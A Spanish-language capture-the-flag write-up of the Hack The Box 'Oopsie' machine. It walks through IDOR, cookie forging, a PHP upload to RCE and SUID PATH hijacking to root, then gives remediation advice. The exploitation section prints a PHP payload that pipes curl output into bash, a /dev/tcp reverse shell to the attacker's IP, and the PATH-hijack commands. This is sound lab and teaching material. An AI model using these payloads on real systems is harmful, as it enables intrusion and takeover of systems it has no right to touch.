# Oopsie — Hack The Box

| Campo | Valor |
|-------|-------|
| Plataforma | Hack The Box |
| Sistema operativo | Linux (Ubuntu) |
| Dificultad | Very Easy |
| Categoría | Starting Point (Tier 2) |
| IP | 10.129.72.252 |
| Técnicas | IDOR, manipulación de cookies, file upload → RCE, PATH hijacking en binario SUID |
| Autor del writeup | Samuel Sarmiento |

---

## Resumen ejecutivo

La aplicación web *MegaCorp Automotive* expone un panel de login accesible como invitado y un control de acceso roto (**Broken Access Control**). A través de un **IDOR** se enumeran las cuentas del sistema y se obtiene el identificador del administrador; falsificando las **cookies** de sesión se accede al panel de administración, que permite **subir archivos sin validación**. Con ello se consigue ejecución remota de código y una reverse shell como `www-data`. Dentro del sistema se encuentran credenciales en texto plano en `db.php`, que dan acceso SSH como `robert`. Finalmente, un **binario SUID** (`bugtracker`) que invoca `cat` sin ruta absoluta permite un **secuestro de PATH** y la escalada a `root`.

**Cadena de ataque:** `Recon → IDOR → Cookie forging → File upload RCE → www-data → db.php (robert) → PATH hijack SUID → root`

---

## 1. Reconocimiento

### 1.1 Conexión a la VPN

```bash
sudo openvpn Oopsie.ovpn
ip a            # verificar la interfaz tun0 y la conectividad
```

### 1.2 Escaneo de puertos

```bash
sudo nmap -privileged -sV -sC -oN escaneo_oopsie.txt 10.129.72.252
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-server-header: Apache/2.4.29 (Ubuntu)
|_http-title: Welcome
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

| Puerto | Servicio | Versión |
|--------|----------|---------|
| 22 | SSH | OpenSSH 7.6p1 |
| 80 | HTTP | Apache 2.4.29 |

### 1.3 Enumeración web

El puerto 80 sirve el sitio de *MegaCorp Automotive*. Interceptando el tráfico con **Burp Suite** + **FoxyProxy** se descubre la ruta de login `/cdn-cgi/login`.

![Sitio MegaCorp Automotive](img/01-web-megacorp.png)

En el login existe la opción de entrar como **invitado** (`/cdn-cgi/login/?guest=true`), que valida la sesión sin contraseña.

---

## 2. Explotación — Acceso inicial

### 2.1 Broken Access Control: IDOR (CWE-639)

**Qué es:** una referencia directa a objeto insegura permite acceder a datos de otros usuarios cambiando un identificador manejado por el cliente.

Ya dentro como invitado, el panel de cuentas usa un parámetro `id` en la URL:

```
http://10.129.72.252/cdn-cgi/login/admin.php?content=accounts&id=2
```

El `id=2` corresponde al propio invitado (Access ID `2233`).

![Cuenta del invitado vía IDOR](img/02-idor-guest.png)

Iterando el valor del parámetro se enumeran otras cuentas. Con `id=1` se obtiene la del **administrador** (Access ID `34322`):

![Cuenta de administrador vía IDOR](img/03-idor-admin.png)

| id | Usuario | Access ID | Correo |
|----|---------|-----------|--------|
| 1 | admin | 34322 | admin@megacorp.com |
| 2 | guest | 2233 | guest@megacorp.com |
| 4 | john | 8832 | john@tafcz.co.uk |

### 2.2 Falsificación de cookies

El acceso al panel depende de las cookies `role` y `user`, no de una sesión validada en el servidor. Se modifican con el Access ID del administrador:

```
role=admin
user=34322
```

![Cookies modificadas a admin](img/04-cookies-admin.png)

Con esas cookies se accede al panel de administración, que incluye la sección **Uploads**.

### 2.3 File upload → RCE (CWE-434)

El formulario de subida no valida la extensión ni el tipo de archivo, por lo que se sube un `.php`. Primero se prueba un archivo inocuo para confirmar que Apache ejecuta el PHP subido y la ruta donde queda (`/uploads/`):

![Archivo subido correctamente](img/05-upload-ok.png)

Confirmado esto, se sube un `pandas.php` que descarga y ejecuta un script desde nuestra máquina:

```php
<?php system('curl http://10.10.15.252:8000/img | bash'); ?>
```

El archivo `img` contiene la reverse shell:

```bash
/bin/bash -i >& /dev/tcp/10.10.15.252/9001 0>&1
```

En paralelo se levantan el servidor que sirve `img` y el listener:

```bash
python3 -m http.server 8000      # sirve el archivo 'img'
nc -lvnp 9001                    # recibe la reverse shell
```

Al visitar `http://10.129.72.252/uploads/pandas.php` se obtiene shell como `www-data`:

![Reverse shell como www-data](img/06-revshell-www-data.png)

> Nota: hubo que reenviar el `pandas.php` tras un primer intento fallido en el que el servidor no recibió la conexión.

---

## 3. Post-explotación / Movimiento lateral

Dentro de `/var/www/html/cdn-cgi/login/` se encuentra `db.php` con credenciales de base de datos en texto plano:

![db.php con credenciales (censuradas)](img/09-dbphp-censored.png)

```php
<?php
$conn = mysqli_connect('localhost','robert','**********','garage');
?>
```

Esa contraseña se reutiliza para acceder por SSH como `robert`:

```bash
ssh robert@10.129.72.252
```

**User flag** (`/home/robert/user.txt`): `***censurada***`

---

## 4. Escalada de privilegios — PATH hijacking (CWE-426)

Se buscan binarios asociados al grupo `bugtracker`:

```bash
find / -group bugtracker 2>/dev/null
# /usr/bin/bugtracker
```

![Binario bugtracker](img/07-find-bugtracker.png)

`bugtracker` es un binario **SUID** (se ejecuta con privilegios de root) que internamente llama a `cat` **sin ruta absoluta**. Esto permite un secuestro de PATH: se crea un `cat` falso en un directorio que colocamos primero en el `PATH`.

```bash
cd /tmp
echo '/bin/sh' > cat
chmod +x cat
export PATH=/tmp:$PATH
/usr/bin/bugtracker
```

Al pedir el *Bug ID*, el binario ejecuta nuestro `cat` falso con privilegios de root, abriendo una shell como `root`.

![PATH hijacking](img/08-path-hijack.png)

**Root flag** (`/root/root.txt`): `***censurada***`

---

## 5. Remediación

| Vulnerabilidad | Severidad | Recomendación |
|----------------|-----------|---------------|
| IDOR en `admin.php` | Alta | Validar la autorización en el servidor por cada petición; no exponer identificadores directos. |
| Cookies de rol confiables | Crítica | Gestionar la sesión en el servidor; firmar/cifrar las cookies y no derivar privilegios de valores manipulables por el cliente. |
| Subida de archivos sin validar | Crítica | Validar extensión y MIME, renombrar, guardar fuera del webroot y evitar ejecución en `/uploads`. |
| Credenciales en texto plano en `db.php` | Alta | Usar variables de entorno o un gestor de secretos; restringir permisos del archivo. |
| SUID `bugtracker` con `cat` relativo | Crítica | Invocar binarios con ruta absoluta; revisar la necesidad del bit SUID. |

---

## 6. Lecciones aprendidas

- Un control de acceso basado en cookies del cliente es trivial de saltar; la autorización debe vivir en el servidor.
- El `PATH hijacking` es un vector clásico cuando un binario privilegiado llama a comandos sin ruta absoluta (ver [GTFOBins](https://gtfobins.github.io/)).

## Referencias

- [GTFOBins](https://gtfobins.github.io/)
- [HackTricks — Linux Privilege Escalation](https://book.hacktricks.wiki/)
- [OWASP — Broken Access Control](https://owasp.org/Top10/A01_2021-Broken_Access_Control/)
